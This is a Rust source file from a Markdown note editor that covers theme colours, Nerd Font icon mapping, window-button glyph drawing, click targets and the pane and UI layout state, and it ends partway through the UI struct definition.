//! Turning the workspace into a [`Scene`]: which lines are on screen and how
//! each is shown (rendered Markdown, or source on the line being edited),
//! where the cursor, selection and search matches fall, the tab bar, status
//! line and side panel, and the menu or picker on top.

use std::{
    collections::HashMap,
    ops::Range,
    sync::{Arc, OnceLock},
    time::{Duration, Instant},
};

use folio_app::{
    Beside, Command, Completion, Icon, InputBox, Menu, Numbers, Output, Overlay, Panel, Picker,
    PickerKind, Speller, View,
    check::Problem,
    folders,
    markdown::{self, Block, LABEL_COLORS, LineKind, Tone, Typeset, label_color},
    page::{Control, SettingsPage},
    talk::{Entry, Status, Talk},
    theme::Colours,
};
use folio_core::{Anchor, structure::Heading};
use folio_editor::{Editor, Keymap, Mode, Rope, Scroll, line_end, line_start};
use folio_typst::{Look, MathSyntax, Outcome, Picture, Piece, Renderer};
use glyphon::{
    Attrs, AttrsList, AttrsOwned, Buffer, BufferLine, Cursor, Family, FontSystem, Metrics, Shaping,
    Style, Weight, Wrap,
    cosmic_text::{Hinting, LineEnding},
};

use crate::{
    scene::{Image, Layer, Quad, Rgba, Scene, TextBlock},
    web,
};

mod terminal;

/// The bundled monospace face, in every weight and in italic. Characters it
/// lacks are filled in from system fonts.
pub const FONT_FAMILY: &str = betamax_fonts::JETBRAINS_MONO_FAMILY;

/// Width of one character of the bundled font, as a fraction of its size.
const ADVANCE_EM: f32 = 0.6;

/// The typeface that pictures are characters of, if one is installed: a
/// Nerd Font, which has a few thousand of them at agreed places.
static ICONS: OnceLock<Option<String>> = OnceLock::new();

/// Look among the typefaces there are for one that has pictures in it: one
/// made to fit a cell before one that is not, and one that is nothing but
/// pictures before one that is letters too.
fn icon_family(fonts: &FontSystem) -> Option<String> {
    // (What a test sees does not depend on what the machine has installed.)
    if cfg!(test) {
        return None;
    }
    let faces = fonts.db().faces();
    let mut found: Vec<&str> = faces
        .flat_map(|face| face.families.iter().map(|(name, _)| name.as_str()))
        .filter(|name| name.contains("Nerd Font"))
        .collect();
    found.sort_by_key(|name| {
        (
            !name.ends_with("Nerd Font Mono"),
            !name.starts_with("Symbols"),
            name.len(),
        )
    });
    found.first().map(|name| (*name).to_owned())
}

/// The typeface of pictures, if there is one.
fn icon_font() -> Option<&'static str> {
    ICONS.get().and_then(|family| family.as_deref())
}

/// Whether a character is one of a typeface's own, which is where pictures
/// are kept: it means nothing in any other typeface.
fn is_icon(c: char) -> bool {
    matches!(c as u32, 0xE000..=0xF8FF | 0xF0000..=0xFFFFD)
}

/// The picture of something, as a character of a Nerd Font.
fn glyph(icon: Icon) -> &'static str {
    match icon {
        Icon::None => "",
        Icon::Note => "\u{f0f6}",
        Icon::Folder => "\u{f07b}",
        Icon::FolderOpen => "\u{f07c}",
        Icon::Search => "\u{f002}",
        Icon::Heading => "\u{f1dc}",
        Icon::Link => "\u{f0c1}",
        Icon::Back => "\u{f060}",
        Icon::Forward => "\u{f061}",
        Icon::Calendar => "\u{f073}",
        Icon::Inbox => "\u{f01c}",
        Icon::Check => "\u{f046}",
        Icon::Panel => "\u{f0db}",
        Icon::Vault => "\u{f1c0}",
        Icon::Close => "\u{f00d}",
        Icon::Eraser => "\u{f12d}",
        Icon::Book => "\u{f02d}",
        Icon::List => "\u{f03a}",
        Icon::Gear => "\u{f013}",
        Icon::Agent => "\u{f086}",
        Icon::Hide => "\u{f070}",
        Icon::Stop => "\u{f04d}",
        Icon::Undo => "\u{f0e2}",
        Icon::Model => "\u{f2db}",
        Icon::Options => "\u{f1de}",
        Icon::New => "\u{f067}",
        Icon::Move => "\u{f047}",
        Icon::Rename => "\u{f040}",
        Icon::Tag => "\u{f02b}",
        Icon::History => "\u{f1da}",
        Icon::Trash => "\u{f1f8}",
        Icon::Play => "\u{f04b}",
        Icon::PlayAll => "\u{f050}",
        Icon::Keep => "\u{f0c7}",
        Icon::Problem => "\u{f071}",
        Icon::Toggle => "\u{f205}",
        Icon::Markdown => "\u{f1c9}",
        Icon::Eye => "\u{f06e}",
        Icon::Numbers => "\u{f0cb}",
        Icon::Spell => "\u{f031}",
        Icon::Suggest => "\u{f0eb}",
        Icon::Code => "\u{f121}",
        Icon::Magic => "\u{f0d0}",
        Icon::Open => "\u{f08e}",
        Icon::Scroll => "\u{f07d}",
        Icon::Window => "\u{f2d0}",
        Icon::Next => "\u{f054}",
        Icon::Previous => "\u{f053}",
        Icon::Save => "\u{f0c7}",
        Icon::Quit => "\u{f08b}",
        Icon::Tabs => "\u{f24d}",
        Icon::Theme => "\u{f1fc}",
        Icon::Font => "\u{f031}",
        Icon::Size => "\u{f034}",
        Icon::Terminal => "\u{f120}",
        Icon::Clock => "\u{f017}",
        Icon::Menu => "\u{f0c9}",
        Icon::Sync => "\u{f021}",
        Icon::Key => "\u{f084}",
    }
}

/// The picture of something and the space after it, to go before its name:
/// nothing where there are no pictures to be had.
fn iconed(icon: Icon) -> String {
    match (icon_font(), glyph(icon)) {
        (Some(_), picture) if !picture.is_empty() => format!("{picture} "),
        _ => String::new(),
    }
}

/// The size nearest `px` at which a character of text is a whole number of
/// pixels wide, `advance_em` being its width as a part of its size. Set at
/// any other size its letters fall at parts of a pixel, and look soft.
fn snapped(px: f32, advance_em: f32) -> f32 {
    (px * advance_em).round().max(1.0) / advance_em
}

/// Longest line before wrapping, in characters. Prose reads badly wider.
const MAX_COLUMNS: f32 = 88.0;

/// The least room there is for a pane, where there are two: in a window
/// with less than twice this for its note, only the pane with the keys is
/// shown.
const NARROWEST_PANE: f32 = 240.0;

/// Most rows of what code printed that are shown under a block when the
/// output is not kept in the note. (What is in the note can be scrolled
/// through; what is only shown cannot.)
const SHOWN_ROWS: usize = 16;

/// Where in the window what is typed goes, and how large it is set there.
#[derive(Debug, Clone, Copy)]
struct Typing {
    x: f32,
    y: f32,
    tall: f32,
    font_px: f32,
}

/// The first row to show of a list: where it was, moved just far enough for
/// the row that is selected to be among the `most` rows shown, and never so
/// far that there is room left empty below the last row.
fn list_first(was: usize, selected: usize, most: usize, rows: usize) -> usize {
    let most = most.max(1);
    let first = was.min(rows.saturating_sub(most));
    first.clamp((selected + 1).saturating_sub(most), selected)
}

/// What the room for a picture within a line of text is laid out as: a
/// letter, as many bytes long as the space that no line is broken at, which
/// is what the room is written as. It is not drawn.
const ROOM: char = '\u{b5}';

/// Most rows a picker lists at once.
const PICKER_ROWS: usize = 12;

/// The size math is typeset at, in points. Only its ratio to the pixels it
/// is drawn with matters.
const MATH_PT: f32 = 11.0;

/// How much larger than the text around it math is drawn: its letters are
/// small for their size beside those of the text face.
const MATH_SCALE: f32 = 1.15;

pub struct Theme {
    pub background: Rgba,
    pub text: Rgba,
    pub dim: Rgba,
    pub heading: Rgba,
    pub accent: Rgba,
    pub code: Rgba,
    pub code_background: Rgba,
    pub quote: Rgba,
    pub rule: Rgba,
    pub warning: Rgba,
    /// The mark under what will not run, or cannot be typeset.
    pub error: Rgba,
    /// In code: the words of the language, values with names, what is
    /// called, numbers and comments.
    pub keyword: Rgba,
    pub name: Rgba,
    pub call: Rgba,
    pub number: Rgba,
    pub comment: Rgba,
    pub cursor: Rgba,
    pub selection: Rgba,
    pub search_match: Rgba,
    pub current_line: Rgba,
    pub status_background: Rgba,
    pub status_text: Rgba,
    pub panel: Rgba,
    pub panel_border: Rgba,
    pub panel_selected: Rgba,
    pub mode_normal: Rgba,
    pub mode_insert: Rgba,
    pub mode_visual: Rgba,
    /// A page whose picture is not there yet.
    pub paper: Rgba,
    /// The mark under a misspelled word.
    pub misspelled: Rgba,
    /// Text and background for each label colour.
    pub labels: [(Rgba, Rgba); LABEL_COLORS as usize],
}

impl Theme {
    pub fn dark() -> Self {
        Theme {
            background: Rgba::rgb(24, 25, 28),
            text: Rgba::rgb(212, 212, 206),
            dim: Rgba::rgb(118, 122, 130),
            heading: Rgba::rgb(236, 224, 196),
            accent: Rgba::rgb(126, 178, 250),
            code: Rgba::rgb(156, 198, 134),
            code_background: Rgba::rgb(31, 33, 38),
            quote: Rgba::rgb(160, 164, 176),
            rule: Rgba::rgb(58, 61, 70),
            warning: Rgba::rgb(232, 170, 110),
            error: Rgba::rgb(242, 92, 92),
            keyword: Rgba::rgb(198, 150, 232),
            name: Rgba::rgb(128, 214, 208),
            call: Rgba::rgb(126, 178, 250),
            number: Rgba::rgb(240, 190, 120),
            comment: Rgba::rgb(118, 122, 130),
            // Solid rather than translucent: blending happens in linear
            // light, where a faint white wash comes out far too bright.
            cursor: Rgba::rgb(88, 96, 114),
            selection: Rgba::rgb(46, 62, 92),
            search_match: Rgba::rgb(92, 76, 36),
            current_line: Rgba::rgb(30, 31, 35),
            status_background: Rgba::rgb(32, 34, 39),
            status_text: Rgba::rgb(158, 162, 170),
            panel: Rgba::rgb(36, 38, 44),
            panel_border: Rgba::rgb(62, 66, 76),
            panel_selected: Rgba::rgb(52, 60, 78),
            mode_normal: Rgba::rgb(126, 178, 250),
            mode_insert: Rgba::rgb(156, 198, 134),
            mode_visual: Rgba::rgb(198, 150, 232),
            paper: Rgba::rgb(236, 236, 232),
            misspelled: Rgba::rgb(226, 104, 104),
            labels: [
                (Rgba::rgb(142, 190, 255), Rgba::rgb(36, 52, 80)),
                (Rgba::rgb(166, 212, 144), Rgba::rgb(40, 58, 40)),
                (Rgba::rgb(240, 190, 120), Rgba::rgb(74, 54, 28)),
                (Rgba::rgb(214, 164, 242), Rgba::rgb(60, 42, 78)),
                (Rgba::rgb(240, 150, 150), Rgba::rgb(78, 38, 40)),
                (Rgba::rgb(128, 214, 208), Rgba::rgb(30, 62, 62)),
            ],
        }
    }

    /// The colours for light surroundings: dark text on pale paper.
    pub fn light() -> Self {
        Theme {
            background: Rgba::rgb(250, 249, 246),
            text: Rgba::rgb(40, 42, 46),
            dim: Rgba::rgb(108, 112, 120),
            heading: Rgba::rgb(24, 52, 100),
            accent: Rgba::rgb(36, 96, 200),
            code: Rgba::rgb(28, 116, 60),
            code_background: Rgba::rgb(238, 237, 232),
            quote: Rgba::rgb(92, 96, 106),
            rule: Rgba::rgb(210, 209, 203),
            warning: Rgba::rgb(176, 98, 16),
            error: Rgba::rgb(204, 44, 44),
            keyword: Rgba::rgb(130, 60, 172),
            name: Rgba::rgb(0, 118, 120),
            call: Rgba::rgb(30, 90, 190),
            number: Rgba::rgb(166, 98, 0),
            comment: Rgba::rgb(108, 112, 120),
            cursor: Rgba::rgb(172, 184, 206),
            selection: Rgba::rgb(192, 212, 246),
            search_match: Rgba::rgb(250, 226, 140),
            current_line: Rgba::rgb(242, 241, 236),
            status_background: Rgba::rgb(236, 235, 230),
            status_text: Rgba::rgb(78, 82, 90),
            panel: Rgba::rgb(226, 225, 220),
            panel_border: Rgba::rgb(198, 197, 191),
            panel_selected: Rgba::rgb(204, 216, 238),
            mode_normal: Rgba::rgb(36, 96, 200),
            mode_insert: Rgba::rgb(28, 128, 68),
            mode_visual: Rgba::rgb(140, 68, 182),
            paper: Rgba::rgb(255, 255, 255),
            misspelled: Rgba::rgb(212, 60, 60),
            labels: [
                (Rgba::rgb(28, 78, 170), Rgba::rgb(214, 228, 250)),
                (Rgba::rgb(36, 108, 48), Rgba::rgb(216, 238, 212)),
                (Rgba::rgb(148, 88, 8), Rgba::rgb(250, 232, 198)),
                (Rgba::rgb(118, 58, 160), Rgba::rgb(236, 222, 246)),
                (Rgba::rgb(170, 48, 48), Rgba::rgb(250, 222, 222)),
                (Rgba::rgb(16, 108, 104), Rgba::rgb(208, 238, 234)),
            ],
        }
    }

    /// The colours a vault has chosen: one of the sets that come with the
    /// program, with whatever the vault's own theme says in place of it.
    /// What is written for a colour and is not one is passed over.
    pub fn of(colours: &Colours) -> Self {
        let mut theme = match colours.light {
            true => Theme::light(),
            false => Theme::dark(),
        };
        for (name, written) in &colours.set {
            let Some(colour) = colour(written) else {
                continue;
            };
            let place = match name.as_str() {
                "background" => &mut theme.background,
                "text" => &mut theme.text,
                "dim" => &mut theme.dim,
                "heading" => &mut theme.heading,
                "accent" => &mut theme.accent,
                "code" => &mut theme.code,
                "code_background" => &mut theme.code_background,
                "quote" => &mut theme.quote,
                "rule" => &mut theme.rule,
                "warning" => &mut theme.warning,
                "error" => &mut theme.error,
                "keyword" => &mut theme.keyword,
                "name" => &mut theme.name,
                "call" => &mut theme.call,
                "number" => &mut theme.number,
                "comment" => &mut theme.comment,
                "cursor" => &mut theme.cursor,
                "selection" => &mut theme.selection,
                "search_match" => &mut theme.search_match,
                "current_line" => &mut theme.current_line,
                "status_background" => &mut theme.status_background,
                "status_text" => &mut theme.status_text,
                "panel" => &mut theme.panel,
                "panel_border" => &mut theme.panel_border,
                "panel_selected" => &mut theme.panel_selected,
                "mode_normal" => &mut theme.mode_normal,
                "mode_insert" => &mut theme.mode_insert,
                "mode_visual" => &mut theme.mode_visual,
                "misspelled" => &mut theme.misspelled,
                _ => continue,
            };
            *place = colour;
        }
        // A theme with colours of its own has its labels in them: each of
        // its hues, on a ground that is mostly the page's.
        if !colours.set.is_empty() {
            let hues = [
                theme.accent,
                theme.code,
                theme.number,
                theme.keyword,
                theme.error,
                theme.name,
            ];
            for (label, hue) in theme.labels.iter_mut().zip(hues) {
                *label = (hue, mixed(hue, theme.background, 0.8));
            }
            theme.paper = match colours.light {
                true => Rgba::rgb(255, 255, 255),
                false => Rgba::rgb(236, 236, 232),
            };
        }
        theme
    }

    fn tone(&self, tone: Tone) -> Rgba {
        match tone {
            Tone::Text => self.text,
            Tone::Dim | Tone::Done => self.dim,
            Tone::Heading => self.heading,
            Tone::Marker | Tone::Link => self.accent,
            Tone::Code => self.code,
            Tone::Quote => self.quote,
            Tone::Keyword => self.keyword,
            Tone::Name => self.name,
            Tone::Call => self.call,
            Tone::Number => self.number,
            Tone::Comment => self.comment,
            Tone::Label(color) => self.labels[color as usize % self.labels.len()].0,
        }
    }
}

/// A colour part of the way from one to another: none of the way is the
/// first, all of the way the second.
fn mixed(from: Rgba, to: Rgba, way: f32) -> Rgba {
    let part = |from: u8, to: u8| (from as f32 + (to as f32 - from as f32) * way).round() as u8;
    Rgba::rgb(part(from.0, to.0), part(from.1, to.1), part(from.2, to.2))
}

/// A colour as it is written in a theme: `#rrggbb`, or `#rgb`.
fn colour(written: &str) -> Option<Rgba> {
    let digits = written.trim().strip_prefix('#')?;
    let part = |from: usize, len: usize| {
        let part = digits.get(from..from + len)?;
        let value = u8::from_str_radix(part, 16).ok()?;
        // One digit stands for itself twice: `c` is `cc`.
        Some(if len == 1 { value * 17 } else { value })
    };
    match digits.len() {
        6 => Some(Rgba::rgb(part(0, 2)?, part(2, 2)?, part(4, 2)?)),
        3 => Some(Rgba::rgb(part(0, 1)?, part(1, 1)?, part(2, 1)?)),
        _ => None,
    }
}

/// What has been said in a conversation with an agent, laid out.
struct Said {
    /// What it was laid out from: how much had been said, the room, and
    /// how many pictures had been made.
    key: (u64, u32, u32, u64),
    buffer: Buffer,
    tall: f32,
    /// What is drawn behind each line.
    marks: Vec<Mark>,
    /// The typeset pieces in it: the line each is on, the bytes of the line
    /// left for it (none for one with a line to itself), and its picture.
    pictures: Vec<(usize, Option<Range<usize>>, Arc<Picture>)>,
    placed: Placed,
}

/// A page of a Typst note's preview as it was laid out: which page it is,
/// where in the window its top left corner is, how many pixels a point of
/// it is drawn as, and the part of the window it is seen in.
#[derive(Debug, Clone, Copy, PartialEq)]
struct PagePlace {
    page: usize,
    x: f32,
    y: f32,
    pixels_per_pt: f32,
    seen: Rect,
}

/// What is drawn behind a line of a conversation.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Mark {
    None,
    /// A line of a block of code.
    Code,
    /// A rule across.
    Rule,
}

/// What a click landed on.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Target {
    /// A position in the note's text.
    Text(usize),
    /// The checkbox of the task on the line that holds this position.
    Checkbox(usize),
    /// The pane that has not got the keys, where the window is split in
    /// two: a click there gives it them.
    OtherPane,
    /// A place on a page of a Typst note's preview: which page, counting
    /// from nothing, and how far across it and down it, in thousandths of
    /// a point of the page.
    Page(usize, i32, i32),
    /// A heading in the side panel, by its line.
    Heading(usize),
    /// A note in the side panel.
    Note(String),
    /// A folder in the side panel, to open out or close up.
    Folder(String),
    /// The panel of the conversation with an agent: a click there gives it
    /// the keys.
    Agent,
    /// One of the answers an agent offers, by its place among them.
    AgentChoice(usize),
    /// The terminal's pane: a click there gives it the keys.
    Terminal,
    /// A label in the side panel.
    Label(String),
    /// A button that does what a command does.
    Command(Command),
    /// The button that opens the menu of quick actions.
    Menu,
    /// A tab, by its place.
    Tab(usize),
    /// A row of the list that is up.
    Row(usize),
    /// A button on a row of the list: the row, and which of its buttons.
    RowButton(usize, usize),
    /// An entry of the menu of quick actions.
    MenuEntry(usize),
    /// Somewhere on a list or menu that does nothing in itself; a click
    /// there is not a click away from it.
    Inside,
    /// A row of the page of settings.
    Setting(usize),
    /// A part of what changes a row of that page: the row, and which part.
    SettingPart(usize, usize),
    /// One of the window's own buttons, or the bar it is moved by.
    Window(Frame),
}

/// The parts of the bar across the top of the window that are the
/// window's own: its buttons, and the bar itself, which it is moved by.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum Frame {
    Minimize,
    Maximize,
    Close,
    Drag,
}

/// How the window is, for the bar across its top: whether it is as large
/// as it can be, and whether it is over the whole screen.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub struct Chrome {
    pub maximized: bool,
    pub fullscreen: bool,
}

/// The mark on one of the window's own buttons.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
enum FrameGlyph {
    Minimize,
    Maximize,
    Restore,
    Close,
    /// Not one of the window's: the mark of the settings.
    Gear,
}

/// Draw the mark of one of the window's buttons: `size` pixels each way,
/// in lines `stroke` pixels thick.
fn frame_glyph(glyph: FrameGlyph, size: u32, stroke: u32, ink: Rgba) -> Picture {
    let (whole, thick) = (size as f32, stroke as f32);
    // On the edge of a square, and not inside it.
    let outline = |x: f32, y: f32, [left, top, right, bottom]: [f32; 4]| {
        let within = x >= left && x < right && y >= top && y < bottom;
        let hollow =
            x >= left + thick && x < right - thick && y >= top + thick && y < bottom - thick;
        within && !hollow
    };
    let drawn = |x: f32, y: f32| match glyph {
        FrameGlyph::Minimize => {
            let middle = (whole / 2.0).floor();
            y >= middle && y < middle + thick
        }
        FrameGlyph::Maximize => outline(x, y, [0.0, 0.0, whole, whole]),
        FrameGlyph::Restore => {
            // One square in front of another.
            let off = (whole * 0.2).round().max(thick + 1.0);
            let front = [0.0, off, whole - off, whole];
            let back = [off, 0.0, whole, whole - off];
            let hidden = x >= front[0] && x < front[2] && y >= front[1] && y < front[3];
            outline(x, y, front) || (outline(x, y, back) && !hidden)
        }
        FrameGlyph::Close => {
            let half = thick * 0.85;
            (x - y).abs() <= half || (x + y - whole).abs() <= half
        }
        FrameGlyph::Gear => {
            // A wheel with a hole in the middle and eight teeth round it:
            // further out where a tooth is, and each tooth as wide as the
            // gap beside it.
            let (across, down) = (x - whole / 2.0, y - whole / 2.0);
            let out = (across * across + down * down).sqrt();
            let turn = down.atan2(across) / std::f32::consts::TAU * 8.0;
            let tooth = (turn - turn.floor() - 0.5).abs() < 0.25;
            let rim = match tooth {
                true => whole * 0.5,
                false => whole * 0.37,
            };
            out <= rim && out >= whole * 0.17
        }
    };
    // Each pixel is as opaque as the part of it the mark covers.
    const SAMPLES: u32 = 4;
    let mut rgba = Vec::with_capacity((size * size * 4) as usize);
    for row in 0..size {
        for column in 0..size {
            let mut covered = 0;
            for down in 0..SAMPLES {
                for across in 0..SAMPLES {
                    let x = column as f32 + (across as f32 + 0.5) / SAMPLES as f32;
                    let y = row as f32 + (down as f32 + 0.5) / SAMPLES as f32;
                    covered += u32::from(drawn(x, y));
                }
            }
            let alpha = (covered * 255 / (SAMPLES * SAMPLES)) as u8;
            rgba.extend([ink.0, ink.1, ink.2, alpha]);
        }
    }
    Picture {
        width: size,
        height: size,
        rgba,
        baseline: None,
    }
}

/// Put a rectangle with rounded corners on a layer, over what is on it.
fn round_quad(quads: &mut Vec<Quad>, rounds: &mut Vec<(usize, f32)>, quad: Quad, radius: f32) {
    rounds.push((quads.len(), radius));
    quads.push(quad);
}

/// The part of one rectangle that is inside another.
fn meet(one: Rect, other: Rect) -> Rect {
    [
        one[0].max(other[0]),
        one[1].max(other[1]),
        one[2].min(other[2]),
        one[3].min(other[3]),
    ]
}

/// The part of a rectangle that is inside another, as something to fill
/// (with a colour yet to be said); nothing, if none of it is.
fn clipped_quad(rect: Rect, within: Rect) -> Option<Quad> {
    let [left, top, right, bottom] = meet(rect, within);
    (right > left && bottom > top).then_some(Quad {
        x: left,
        y: top,
        w: right - left,
        h: bottom - top,
        color: Rgba::rgb(0, 0, 0),
    })
}

/// A rectangle on screen: left, top, right, bottom.
type Rect = [f32; 4];

/// A row of the body: how it is displayed, and what is laid out for it.
type Row = (markdown::Line, BufferLine);

/// A row of the side panel.
enum SideRow {
    /// The name of a section, and how many things are in it.
    Header(&'static str, usize),
    Item {
        text: String,
        color: Rgba,
        target: Option<Target>,
        /// The one that is where the reader is now: the note being shown,
        /// the heading the cursor is under.
        current: bool,
        /// A colour to back the text with, as a label has.
        chip: Option<Rgba>,
    },
    Gap,
}

/// What `body` was last built from; if none of it changed, the laid-out text
/// is reused.
#[derive(PartialEq)]
struct BodyKey {
    path: String,
    revision: u64,
    top_line: usize,
    rows: usize,
    width: u32,
    scale: u32,
    rendered: bool,
    /// Where in its line the cursor is, when that line may hold a piece
    /// (math, a picture) that the cursor can be in or out of.
    inline: Option<usize>,
    /// Where the text starts, across the window: what is beside it moves
    /// with it.
    left: u32,
    cursor_line: usize,
    math: MathSyntax,
    numbers: Numbers,
    /// How many pictures had been made: a new one may belong in the text.
    pictures: u64,
    /// Which showing of what code printed this was built with.
    outputs: u64,
    /// And which sayings of how tall its pages are.
    pages: u64,
}

/// Room made in the text, under a piece that is being edited, for the
/// picture of that piece: while the cursor is in it the piece itself is
/// shown as written.
struct Room {
    /// The row of the body that is the room. It is not a line of the note.
    row: usize,
    picture: Option<Arc<Picture>>,
    /// Why there is no picture, laid out to say so, and where it goes.
    message: Option<(Buffer, Placed)>,
    /// Math standing on its own goes in the middle of the column.
    centred: bool,
}

/// Where a piece of overlay text goes.
struct Placed {
    x: f32,
    y: f32,
    clip: [f32; 4],
}

/// A note as one pane of the window shows it: where the view is in it, its
/// text laid out, and where that is in the window. A window has one, or
/// two side by side.
struct Pane {
    /// The pane's own stretch of the window, from its left edge to its
    /// right: all of the note's room, or half of it.
    left: f32,
    right: f32,
    /// First document line on screen, for the tab being shown.
    top_line: usize,
    /// How much of that line is above the top of the text, in pixels: the
    /// view is not held to whole lines, which with a picture in the note
    /// would be a long way to move at once. And the note it is so for.
    lift: f32,
    lift_of: String,
    /// How far the wheel has still to move the view, in pixels down.
    wheel: f32,
    /// The cursor and text for which the wheel left the cursor out of
    /// sight, there being no line wholly in view to put it on: the view
    /// stays where the wheel put it until one of them changes.
    adrift: Option<(usize, u64)>,
    /// For the pane that has not got the keys: the text its first line
    /// was the first line of, and a marker on that line. What is typed
    /// in the other pane, above here in the same note, moves the lines
    /// down the note and not down the pane, as in Vim.
    held: Option<(u64, Anchor)>,
    body: Buffer,
    body_key: Option<BodyKey>,
    /// How each line in `body` is displayed, in the same order.
    lines: Vec<markdown::Line>,
    /// The block state at `top_line`, so that scrolling within a long note
    /// does not re-read everything above.
    block_at_top: Option<(String, u64, usize, Block)>,
    /// The character the cursor is on, laid out again in the colour of
    /// text: under a block cursor a dim character (markup, say) could not
    /// be made out.
    cursor_glyph: Option<(Buffer, Placed)>,
    /// The numbers of the lines on screen, each laid out, with where it
    /// goes from the top of the text and from its left edge (to the left
    /// of it).
    gutter: Vec<(Buffer, f32, f32)>,
    /// How the note being shown writes its math, and where in the vault it
    /// is.
    math: MathSyntax,
    folder: String,
    /// Room made under the piece the cursor is in, for the picture of it.
    room: Option<Room>,
    /// The rows of the body that are not lines of the note, in order: the
    /// room, and what code printed that is shown without being in the note.
    extras: Vec<usize>,
    /// Those of them that are the rooms of pages of output: the row, the
    /// page (its path in the vault), and which run made it.
    pages: Vec<(usize, String, u64)>,
    /// Which pane this is: the left one or the only one, or the right one.
    side: usize,
    /// The last picture shown of a piece being edited, and which piece (the
    /// note, its first line, and where in the line it starts): shown until
    /// the picture of what it has become is made.
    last_preview: Option<((String, usize, usize), Arc<Picture>)>,
    /// Where the text starts across the window, and how wide it is.
    body_left: f32,
    text_width: f32,
}

impl Pane {
    fn new(fonts: &mut FontSystem) -> Self {
        Pane {
            left: 0.0,
            right: 0.0,
            top_line: 0,
            lift: 0.0,
            lift_of: String::new(),
            wheel: 0.0,
            adrift: None,
            held: None,
            body: Buffer::new(fonts, Metrics::new(15.0, 23.0)),
            body_key: None,
            lines: Vec::new(),
            block_at_top: None,
            cursor_glyph: None,
            gutter: Vec::new(),
            math: MathSyntax::Latex,
            folder: String::new(),
            room: None,
            extras: Vec::new(),
            pages: Vec::new(),
            side: 0,
            last_preview: None,
            body_left: 0.0,
            text_width: 0.0,
        }
    }

    /// Forget what was kept of a vault that is no longer the one shown.
    fn forget(&mut self) {
        self.body_key = None;
        self.block_at_top = None;
        self.last_preview = None;
        self.room = None;
        self.held = None;
        self.lift_of.clear();
        (self.top_line, self.lift, self.wheel, self.adrift) = (0, 0.0, 0.0, None);
    }
}

pub struct Ui {
    theme: Theme,
    /// What the vault has said of the colours, which `theme` was made from.
    colours: Colours,
    scale: f32,
    width: f32,
    height: f32,
    /// The note as the pane with the keys shows it: the only pane, unless
    /// the window is split in two. While a frame is being laid out it is
    /// the pane being laid out, whichever that is: what lays a pane out
    /// works on this one, and the two change places for the other's turn.
    pane: Pane,
    /// The pane that has not got the keys, where the window is split in
    /// two and has room for both.
    other: Option<Pane>,
    /// Whether the pane with the keys was the right-hand one when a frame
    /// was last laid out, if there were two.
    keys_right: Option<bool>,
    /// Whether frames follow one another, so that the view can glide to
    /// where it is going: a window's do, a frame drawn once has no next.
    animated: bool,
    /// Whether the view has further to go, and so wants another frame.
    gliding: bool,
    /// When the last frame was laid out.
    last_frame: Option<Instant>,
    tabs: Buffer,
    status_left: Buffer,
    status_right: Buffer,
    side: Buffer,
    /// The buttons along the top of the side panel.
    side_tools: Buffer,
    /// How far down the side panel is scrolled, and how tall what is in it
    /// is.
    side_scroll: f32,
    side_content: f32,
    /// Where the list in the side panel starts, down the window.
    side_list_top: f32,
    /// What can be clicked outside the note's text: tabs, buttons, the rows
    /// of the side panel. Later ones are on top.
    chrome_targets: Vec<(Rect, Target)>,
    /// What can be clicked on the menu or list that is up, and the frame of
    /// it: a click inside the frame is not a click away.
    overlay_targets: Vec<(Rect, Target)>,
    overlay_frame: Option<Rect>,
    /// Whether the menu or list that is up has every click while it is up.
    /// The page of settings does not: what is around it can be clicked.
    overlay_modal: bool,
    /// The bar across the top as the window's own, where the window draws
    /// that itself: how the window is, the buttons, and the bar it is moved
    /// by; and the marks on the buttons, once drawn.
    chrome: Option<Chrome>,
    window_targets: Vec<(Rect, Target)>,
    title_bar: Option<Rect>,
    frame_glyphs: HashMap<(FrameGlyph, u32, Rgba), Arc<Picture>>,
    /// Where the tabs start and how far they may reach, across the window.
    tabs_x: f32,
    tabs_right: f32,
    /// How far down the page of settings is scrolled.
    page_scroll: f32,
    /// The first row shown of a list that is up.
    list_first: usize,
    /// How wide characters that are not the note's typeface's own have
    /// been found to be, as a part of the size they are set at; and the
    /// typeface they were found so beside.
    wides: HashMap<char, f32>,
    wides_font: String,
    /// What an input method is in the middle of composing: not typed yet,
    /// and shown where it will be.
    preedit: String,
    /// Where in the window what is typed goes, as of the last layout.
    typing_at: Option<Typing>,
    ime_quads: Vec<Quad>,
    ime_text: Vec<(Buffer, Placed)>,
    /// Where the pointer is, for showing what it is over.
    pointer: (f32, f32),
    /// The typeface the note is set in and the size of its text (before the
    /// display's scaling), and how wide a space is in it as a part of its
    /// size.
    font: String,
    font_size: f32,
    advance_em: f32,
    quads: Vec<Quad>,
    /// Rectangles of the note that go over what is selected rather than
    /// under it: the boxes of tasks, which a selection would hide.
    late_quads: Vec<Quad>,
    /// Which of those have rounded corners: see [`Layer::rounds`]. Each of
    /// the three lists of rectangles has such a list beside it.
    rounds: Vec<(usize, f32)>,
    float_rounds: Vec<(usize, f32)>,
    overlay_rounds: Vec<(usize, f32)>,
    /// Typeset pieces of the note, and pages of a preview.
    images: Vec<Image>,
    /// The marks on the window's own buttons, and the gear that is the way
    /// into the settings: drawn over the bars they are on.
    chrome_images: Vec<Image>,
    /// The menu or picker: its rectangles, and its text with positions.
    overlay_quads: Vec<Quad>,
    overlay_images: Vec<Image>,
    overlay_text: Vec<(Buffer, Placed)>,
    /// A change of view asked for by a command, applied at the next layout;
    /// and how far a command has asked the view to move, in pixels down.
    /// Both are asked of the pane that has the keys when it is laid out.
    pending_scroll: Option<Scroll>,
    pending_lines: f32,
    /// Whether lines are numbered down the side, and how.
    numbers: Numbers,
    /// How many words the note has, for the note and revision counted.
    counted: Option<(String, u64, usize)>,
    /// The language of the code running in the note, if any is.
    running: Option<String>,
    /// Typesets math and Typst, off to one side.
    renderer: Renderer,
    /// How far above and below the baseline body text reaches, and the font
    /// size that was measured at.
    edges: Option<(f32, f32, f32)>,
    /// The panel of the conversation with an agent: where it is across the
    /// window, how far back its conversation is scrolled, and its text.
    agent_left: f32,
    agent_width: f32,
    agent_scroll: f32,
    agent_text: Vec<(Buffer, Placed)>,
    /// What has been said, laid out: kept from one frame to the next, and
    /// made again only when the conversation or the room for it changes.
    agent_said: Option<Said>,
    /// The terminal's pane: where it is, and its grid laid out.
    terminal: terminal::Pane,
    /// Pages of output shown in the note: how tall each has said it is, in
